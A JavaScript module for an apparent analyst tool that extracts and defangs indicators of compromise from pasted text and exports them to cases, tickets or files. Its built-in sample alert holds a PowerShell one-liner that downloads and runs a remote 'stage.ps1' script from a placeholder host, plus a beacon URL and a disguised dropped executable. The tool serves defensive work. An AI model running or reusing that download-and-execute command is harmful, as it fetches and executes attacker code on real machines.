import { defangIndicator, describeIps, extractIocs } from "../lib/ioc.js";
import { $, caseButton, copyButton, copyText, download, empty, h, iocActions, live, pill, sendToMenu, ticketButton } from "../ui.js";
import { sendTo } from "../handoff.js";

const LABELS = { url: "URLs", domain: "Domains", ipv4: "IPv4 addresses", ipv6: "IPv6 addresses", email: "Email addresses", sha256: "SHA-256", sha1: "SHA-1", md5: "MD5", cve: "CVEs" };
const DEFANGABLE = new Set(["url", "domain", "ipv4", "email"]); // IPv6 has no common defang form
const SAMPLE = `[ALERT] Suspicious outbound connection - WKS-FIN-07
powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('hxxp://203.0.113[.]66/stage.ps1')"
Beacon: hxxps://cdn-update-check[.]example/api/v2/check?id=88f1 every 60s
Dropped C:\\Users\\Public\\invoice.pdf.exe  SHA256 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08
MD5 5d41402abc4b2a76b9719d911017c592 / internal relay 10.20.3.15 / reply-to billing@acmebank-support[.]example
Exploited CVE-2024-3400 on the edge firewall.`;

const input = $("#input");
let current = {};

function visibleIocs() {
  const r = extractIocs(input.value);
  if (!$("#private").checked) r.ipv4 = describeIps(r.ipv4).filter((x) => x.kind === "public").map((x) => x.ip);
  return r;
}

const show = (type, v) => ($("#defang").checked && DEFANGABLE.has(type) ? defangIndicator(v) : v);

function render() {
  current = visibleIocs();
  const ipInfo = Object.fromEntries(describeIps(current.ipv4).map((x) => [x.ip, x]));
  const total = Object.values(current).reduce((n, list) => n + list.length, 0);
  $("#summary").textContent = total ? `${total} indicator${total > 1 ? "s" : ""}` : "No indicators yet";
  const groups = Object.entries(current)
    .filter(([, list]) => list.length)
    .map(([type, list]) =>
      h(
        "div.ioc-group",
        {},
        h("h3", {}, LABELS[type], h("span.count", {}, `(${list.length})`), copyButton(() => list.map((v) => show(type, v)).join("\n"))),
        h(
          "ul.ioc-list",
          {},
          list.map((v) =>
            h("li", {}, h("span", {}, show(type, v)), type === "ipv4" ? pill(ipInfo[v].kind === "public" ? "medium" : "neutral", ipInfo[v].kind) : null, type === "ipv4" && ipInfo[v].kind !== "public" ? localActions(v, type) : iocActions(v, type)),
          ),
        ),
      ),
    );
  $("#results").replaceChildren(...(groups.length ? groups : [empty("Paste text on the left. Indicators appear here as you type.")]));
}

// Non-public IPs get no reputation pivots (they would leak internal addressing), but can still be sent on or cased.
function localActions(v, type) {
  return h("span.ioc-actions", {}, sendToMenu(v, type), caseButton(() => ({ kind: "ioc", type, value: v }), "+"));
}

const allIocs = () => Object.entries(current).flatMap(([type, list]) => list.map((value) => ({ type, value })));

function asText() {
  return Object.entries(current)
    .filter(([, l]) => l.length)
    .map(([type, list]) => `# ${LABELS[type]}\n${list.map((v) => show(type, v)).join("\n")}`)
    .join("\n\n");
}

$("#copy-all").before(
  caseButton(() => allIocs().map((i) => ({ kind: "ioc", ...i })), "Add all to case"),
  ticketButton(() => {
    const iocs = allIocs();
    return { summary: `${iocs.length} indicator${iocs.length === 1 ? "" : "s"} extracted`, iocs };
  }),
  h("button.small.ghost", { type: "button", title: "Open the incident note builder with these indicators as evidence", onclick: () => sendTo("incident-note-builder", asText()) }, "Incident note →"),
);
$("#copy-all").addEventListener("click", () => copyText(asText()));
$("#csv").addEventListener("click", () => {
  const rows = [["type", "value"], ...Object.entries(current).flatMap(([t, l]) => l.map((v) => [t, show(t, v)]))];
  download("iocs.csv", rows.map((r) => r.map((c) => `"${c.replace(/"/g, '""')}"`).join(",")).join("\n"), "text/csv");
});
$("#json").addEventListener("click", () => {
  const out = Object.fromEntries(Object.entries(current).map(([t, l]) => [t, l.map((v) => show(t, v))]));
  download("iocs.json", JSON.stringify(out, null, 2), "application/json");
});
$("#sample").addEventListener("click", () => { input.value = SAMPLE; render(); });
$("#clear").addEventListener("click", () => { input.value = ""; render(); input.focus(); });
live([input, $("#defang"), $("#private")], render);
